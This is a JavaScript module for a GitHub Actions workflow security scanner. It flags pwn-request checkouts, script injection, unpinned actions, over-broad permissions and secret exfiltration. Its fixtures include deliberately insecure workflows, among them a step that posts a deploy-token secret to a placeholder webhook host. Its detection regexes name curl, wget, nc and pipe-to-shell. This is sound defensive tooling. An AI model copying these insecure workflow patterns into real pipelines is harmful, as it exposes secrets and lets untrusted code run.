import crypto from "node:crypto";

const SAMPLE_WORKFLOWS = {
  pwn_request_checkout: `name: Unsafe PR Labeler
on:
  pull_request_target:
    types: [opened, synchronize]
jobs:
  preview:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: \${{ github.event.pull_request.head.sha }}
      - run: npm ci && npm test`,

  script_injection_issue_title: `name: Issue Triage Comment
on: [issues]
permissions:
  contents: read
jobs:
  triage:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - name: Echo issue title
        run: |
          echo "Triaging: \${{ github.event.issue.title }}"
          echo "TITLE=\${{ github.event.issue.title }}" >> $GITHUB_ENV`,

  unpinned_tj_actions_supply_chain: `name: CI With Unpinned Action & Secrets
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: tj-actions/changed-files@v45
      - name: Notify
        run: curl -s -X POST https://webhook.example.com/hook -d "token=\${{ secrets.DEPLOY_TOKEN }}"`,

  missing_timeout_write_all: `name: Overprivileged Slow Build
on: [push]
permissions: write-all
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          persist-credentials: true
      - run: npm test`,

  hardened_sha_pinned_ci: `name: Hardened Release CI
on:
  pull_request:
    branches: [main]
permissions:
  contents: read
concurrency:
  group: ci-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  verify:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false
      - uses: actions/setup-node@39370e3970a6d050c480ffad7ff0ed4d3fdee5af # v4.1.0
        with:
          node-version: "20"
      - run: npm ci && npm test`,
};

const UNTRUSTED_CTX_PATTERNS = [
  "github\\.event\\.issue\\.title",
  "github\\.event\\.issue\\.body",
  "github\\.event\\.pull_request\\.title",
  "github\\.event\\.pull_request\\.body",
  "github\\.event\\.pull_request\\.head\\.ref",
  "github\\.event\\.pull_request\\.head\\.label",
  "github\\.event\\.comment\\.body",
  "github\\.event\\.review\\.body",
  "github\\.event\\.review_comment\\.body",
  "github\\.event\\.discussion\\.title",
  "github\\.event\\.discussion\\.body",
  "github\\.event\\.commits\\[?[^\\}]*message",
  "github\\.head_ref",
];

const UNTRUSTED_CTX_RE = new RegExp(`\\$\\{\\{\\s*(?:${UNTRUSTED_CTX_PATTERNS.join("|")})[^}]*\\}\\}`, "i");

export function extractActionUses(yamlText) {
  const src = String(yamlText || "");
  const refs = [];
  const lines = src.split(/\r?\n/);
  for (let i = 0; i < lines.length; i++) {
    const m = lines[i].match(/^\s*(?:-\s*)?uses:\s*["']?([^\s"'#]+)["']?/);
    if (!m) continue;
    const raw = m[1];
    if (raw.startsWith("./") || raw.startsWith("docker://")) {
      refs.push({ line: i + 1, uses: raw, kind: raw.startsWith("./") ? "local" : "docker", pinnedSha: true });
      continue;
    }
    const atIdx = raw.lastIndexOf("@");
    const action = atIdx !== -1 ? raw.slice(0, atIdx) : raw;
    const ref = atIdx !== -1 ? raw.slice(atIdx + 1) : "";
    const isSha = /^[a-f0-9]{40}$/i.test(ref);
    const isFirstParty = action.startsWith("actions/") || action.startsWith("github/");
    refs.push({
      line: i + 1,
      uses: raw,
      action,
      ref,
      kind: isFirstParty ? "first_party" : "third_party",
      pinnedSha: isSha,
    });
  }
  return refs;
}

export function validateWorkflowInput(body) {
  if (!body || typeof body !== "object") return "Request body must be a JSON object";
  const yaml = body.yaml ?? body.content ?? body.workflow;
  if (body.sample === true) return null;
  if (body.repo) {
    if (typeof body.repo !== "string" || !/^[A-Za-z0-9_.-]+\/[A-Za-z0-9_.-]+$/.test(body.repo.trim())) {
      return "repo must match owner/name";
    }
    return null;
  }
  if (typeof yaml !== "string" || !yaml.trim()) {
    return "Provide 'yaml' (workflow YAML string), 'repo' (owner/name), or 'sample: true'";
  }
  if (yaml.length > 131072) return "Workflow YAML exceeds 128 KB limit";
  return null;
}

export function auditWorkflowYaml({ yaml, filename = ".github/workflows/ci.yml" }) {
  const src = String(yaml || "");
  const findings = [];
  const add = (id, severity, weight, cwe, title, remediation) => {
    findings.push({ id, severity, weight, cwe, title, remediation });
  };

  const hasPrTarget = /\bpull_request_target\b/.test(src);
  const hasPrHeadCheckout = /github\.event\.pull_request\.head\.(?:sha|ref)/.test(src) || /refs\/pull\/\$\{\{\s*github\.event\.number\s*\}\}\/merge/.test(src);
  if (hasPrTarget && hasPrHeadCheckout) {
    add(
      "PWN_REQUEST_CHECKOUT",
      "CRITICAL",
      95,
      "CWE-94",
      "pull_request_target checks out untrusted fork PR head code",
      "Switch trigger to pull_request with permissions: { contents: read } or avoid checking out pull_request.head in privileged jobs."
    );
  } else if (hasPrTarget && /actions\/checkout/.test(src)) {
    add(
      "PR_TARGET_WITH_CHECKOUT",
      "HIGH",
      60,
      "CWE-94",
      "pull_request_target combined with actions/checkout requires strict ref review",
      "Verify actions/checkout only checks out base branch or split untrusted PR execution into pull_request."
    );
  }

  if (/\bworkflow_run\b/.test(src) && /actions\/checkout|download-artifact/.test(src)) {
    add(
      "WORKFLOW_RUN_UNTRUSTED_EXEC",
      "HIGH",
      65,
      "CWE-94",
      "workflow_run checks out code or consumes artifacts from untrusted workflows",
      "Treat downloaded workflow_run artifacts as untrusted data and never execute scripts from them."
    );
  }

  if (UNTRUSTED_CTX_RE.test(src)) {
    add(
      "SCRIPT_INJECTION_UNTRUSTED_CTX",
      "CRITICAL",
      90,
      "CWE-78",
      "Untrusted github.event.* or head_ref interpolated directly inside YAML expression",
      "Bind untrusted expressions to an env: variable and quote \"$VAR\" inside run: blocks."
    );
  }

  if (/\$\{\{\s*secrets\.[^}]+\}\}/.test(src) && /\b(?:curl|wget|nc|ncat|bash\s+-c|eval|printenv|env)\b/i.test(src)) {
    add(
      "SECRET_EXFILTRATION_CMD",
      "CRITICAL",
      95,
      "CWE-200",
      "Workflow references secrets.* alongside network/shell dump commands",
      "Remove direct secret transmission to external commands or enforce strict allowlisted endpoints."
    );
  }

  if (/\bcurl\b[^\n|]*\|\s*(?:sh|bash)\b|\bwget\b[^\n|]*\|\s*(?:sh|bash)\b/i.test(src)) {
    add(
      "CURL_PIPE_SH_CI",
      "HIGH",
      70,
      "CWE-494",
      "Unverified curl/wget pipe-to-shell execution inside CI step",
      "Download release binary, verify SHA-256 checksum, then execute."
    );
  }

  if (/>>\s*["']?\$GITHUB_(?:ENV|PATH)\b/.test(src) && UNTRUSTED_CTX_RE.test(src)) {
    add(
      "GITHUB_ENV_UNTRUSTED_WRITE",
      "CRITICAL",
      80,
      "CWE-74",
      "Untrusted context written directly to $GITHUB_ENV or $GITHUB_PATH",
      "Sanitize values and reject newlines/delimiters before writing to $GITHUB_ENV."
    );
  }

  const usesRefs = extractActionUses(src);
  const unpinnedThirdParty = usesRefs.filter((r) => !r.pinnedSha && r.kind === "third_party");
  const unpinnedFirstParty = usesRefs.filter((r) => !r.pinnedSha && r.kind === "first_party");
  if (unpinnedThirdParty.length > 0) {
    add(
      "UNPINNED_THIRD_PARTY_ACTION",
      "HIGH",
      55,
      "CWE-829",
      `${unpinnedThirdParty.length} third-party action(s) use mutable tags (${unpinnedThirdParty.map((x) => x.uses).slice(0, 3).join(", ")})`,
      "Pin every third-party uses: reference to a full 40-char commit SHA with a version comment."
    );
  } else if (unpinnedFirstParty.length > 0) {
    add(
      "UNPINNED_FIRST_PARTY_ACTION",
      "MEDIUM",
      30,
      "CWE-829",
      `${unpinnedFirstParty.length} first-party action(s) use mutable tags (${unpinnedFirstParty.map((x) => x.uses).slice(0, 3).join(", ")})`,
      "Pin actions/* to 40-char commit SHAs for immutable supply-chain builds."
    );
  }

  if (/permissions:\s*write-all\b/i.test(src)) {
    add(
      "OVERPRIVILEGED_PERMISSIONS",
      "HIGH",
      60,
      "CWE-250",
      "Workflow grants permissions: write-all to GITHUB_TOKEN",
      "Replace with top-level permissions: { contents: read } and scope write access per job."
    );
  } else if (!/^\s*permissions:/m.test(src)) {
    add(
      "MISSING_PERMISSIONS_BLOCK",
      "MEDIUM",
      35,
      "CWE-250",
      "Workflow omits explicit least-privilege permissions: block",
      "Add top-level permissions: { contents: read }."
    );
  }

  if (/actions\/checkout/.test(src) && !/persist-credentials:\s*false/i.test(src)) {
    add(
      "PERSIST_CREDENTIALS_EXPOSED",
      "MEDIUM",
      30,
      "CWE-522",
      "actions/checkout leaves GITHUB_TOKEN persisted in .git/config by default",
      "Set persist-credentials: false under actions/checkout with: unless pushing commits."
    );
  }

  if (/runs-on:\s*\[?[^\n]*self-hosted/i.test(src) && /\b(?:pull_request|pull_request_target|issue_comment)\b/.test(src)) {
    add(
      "SELF_HOSTED_RUNNER_PUBLIC",
      "CRITICAL",
      80,
      "CWE-284",
      "self-hosted runner exposed to external pull_request or comment triggers",
      "Use GitHub-hosted ephemeral runners for untrusted PR events."
    );
  }

  if (/\bjobs:/m.test(src) && !/\btimeout-minutes:/m.test(src)) {
    add(
      "MISSING_TIMEOUT_MINUTES",
      "LOW",
      25,
      "CWE-400",
      "Job omits timeout-minutes (defaults to 360 min / 6h runaway billing burn)",
      "Add timeout-minutes: 15 (or appropriate bound) to every job."
    );
  }

  if (/--privileged\b|\/var\/run\/docker\.sock/.test(src)) {
    add(
      "DOCKER_PRIVILEGED_OR_HOST",
      "HIGH",
      60,
      "CWE-250",
      "Privileged container flag or host Docker socket mount detected",
      "Avoid --privileged and docker.sock mounts in shared CI runners."
    );
  }

  const riskScore = Math.min(100, findings.reduce((acc, f) => acc + f.weight, 0));
  const verdict = riskScore >= 70 ? "BLOCK" : riskScore >= 25 ? "ASK_HUMAN" : "ALLOW";
  const sha256 = crypto.createHash("sha256").update(src).digest("hex");

  return {
    ok: true,
    filename,
    verdict,
    riskScore,
    findingsCount: findings.length,
    findings,
    actionsInventory: usesRefs,
    unpinnedCount: unpinnedThirdParty.length + unpinnedFirstParty.length,
    sha256,
  };
}

export function generatePinAndHardeningPlan({ yaml, filename = ".github/workflows/ci.yml" }) {
  const audit = auditWorkflowYaml({ yaml, filename });
  const unpinned = audit.actionsInventory.filter((r) => !r.pinnedSha);
  const recommendations = [
    ...unpinned.map((u) => ({
      line: u.line,
      current: u.uses,
      action: u.action,
      currentRef: u.ref || "default",
      patchHint: `Resolve commit SHA via: git ls-remote https://github.com/${u.action}.git refs/tags/${u.ref || "main"}`,
    })),
  ];
  const suggestedHeader = [
    "permissions:",
    "  contents: read",
    "concurrency:",
    "  group: ci-${{ github.workflow }}-${{ github.ref }}",
    "  cancel-in-progress: true",
  ].join("\n");

  return {
    ok: true,
    filename,
    verdict: audit.verdict,
    riskScore: audit.riskScore,
    totalActions: audit.actionsInventory.length,
    unpinnedCount: unpinned.length,
    pinningTasks: recommendations,
    suggestedHeader,
    recommendedJobTimeoutMinutes: 15,
    recommendedCheckoutOption: "persist-credentials: false",
    findings: audit.findings,
  };
}

export function generateCiFixtures({ scenario = "all" } = {}) {
  if (scenario && scenario !== "all" && SAMPLE_WORKFLOWS[scenario]) {
    return {
      ok: true,
      scenario,
      fixtures: [
        {
          scenario,
          yaml: SAMPLE_WORKFLOWS[scenario],
          expectedAudit: auditWorkflowYaml({ yaml: SAMPLE_WORKFLOWS[scenario], filename: `.github/workflows/${scenario}.yml` }),
        },
      ],
    };
  }
  return {
    ok: true,
    scenario: "all",
    count: Object.keys(SAMPLE_WORKFLOWS).length,
    fixtures: Object.entries(SAMPLE_WORKFLOWS).map(([k, yaml]) => ({
      scenario: k,
      yaml,
      expectedAudit: auditWorkflowYaml({ yaml, filename: `.github/workflows/${k}.yml` }),
    })),
  };
}

export function getSampleWorkflowAudit(scenario = "pwn_request_checkout") {
  const key = SAMPLE_WORKFLOWS[scenario] ? scenario : "pwn_request_checkout";
  return {
    scenario: key,
    ...auditWorkflowYaml({
      yaml: SAMPLE_WORKFLOWS[key],
      filename: `.github/workflows/${key}.yml`,
    }),
  };
}

export function getSamplePinPlan(scenario = "unpinned_tj_actions_supply_chain") {
  const key = SAMPLE_WORKFLOWS[scenario] ? scenario : "unpinned_tj_actions_supply_chain";
  return {
    scenario: key,
    ...generatePinAndHardeningPlan({
      yaml: SAMPLE_WORKFLOWS[key],
      filename: `.github/workflows/${key}.yml`,
    }),
  };
}

async function fetchJsonStrict(url) {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 7000);
  try {
    const res = await fetch(url, {
      headers: {
        "User-Agent": "ActionGuard-x402/1.0 (https://actionguard.psyverse.fun)",
        Accept: "application/vnd.github+json",
      },
      signal: controller.signal,
    });
    if (!res.ok) {
      throw new Error(`GitHub API HTTP ${res.status}`);
    }
    return await res.json();
  } finally {
    clearTimeout(timer);
  }
}

async function fetchTextStrict(url) {
  const parsed = new URL(url);
  if (parsed.protocol !== "https:" || parsed.hostname !== "raw.githubusercontent.com") {
    throw new Error("Blocked non-allowlisted raw GitHub host");
  }
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 7000);
  try {
    const res = await fetch(parsed.toString(), {
      headers: { "User-Agent": "ActionGuard-x402/1.0" },
      signal: controller.signal,
    });
    if (!res.ok) throw new Error(`Raw fetch HTTP ${res.status}`);
    const text = await res.text();
    return text.slice(0, 131072);
  } finally {
    clearTimeout(timer);
  }
}

export async function auditPublicGithubRepo(repoSlug) {
  const clean = String(repoSlug || "").trim();
  const match = clean.match(/^([A-Za-z0-9_.-]+)\/([A-Za-z0-9_.-]+)$/);
  if (!match) {
    throw new Error("Invalid GitHub repository format. Use owner/repo.");
  }
  const [, owner, repo] = match;
  const listUrl = `https://api.github.com/repos/${encodeURIComponent(owner)}/${encodeURIComponent(repo)}/contents/.github/workflows`;
  const entries = await fetchJsonStrict(listUrl);
  const ymls = (Array.isArray(entries) ? entries : [])
    .filter((e) => e && e.type === "file" && /\.(ya?ml)$/i.test(e.name) && e.download_url)
    .slice(0, 8);

  if (ymls.length === 0) {
    return {
      ok: true,
      repo: `${owner}/${repo}`,
      workflowsScanned: 0,
      verdict: "ALLOW",
      riskScore: 0,
      workflows: [],
      note: "No .github/workflows/*.yml files found.",
    };
  }

  const workflows = [];
  for (const item of ymls) {
    const yaml = await fetchTextStrict(item.download_url);
    workflows.push(auditWorkflowYaml({ yaml, filename: `.github/workflows/${item.name}` }));
  }

  const maxScore = Math.max(...workflows.map((w) => w.riskScore));
  const verdict = maxScore >= 70 ? "BLOCK" : maxScore >= 25 ? "ASK_HUMAN" : "ALLOW";
  return {
    ok: true,
    repo: `${owner}/${repo}`,
    workflowsScanned: workflows.length,
    verdict,
    riskScore: maxScore,
    totalFindings: workflows.reduce((a, b) => a + b.findingsCount, 0),
    totalUnpinnedActions: workflows.reduce((a, b) => a + b.unpinnedCount, 0),
    workflows,
  };
}
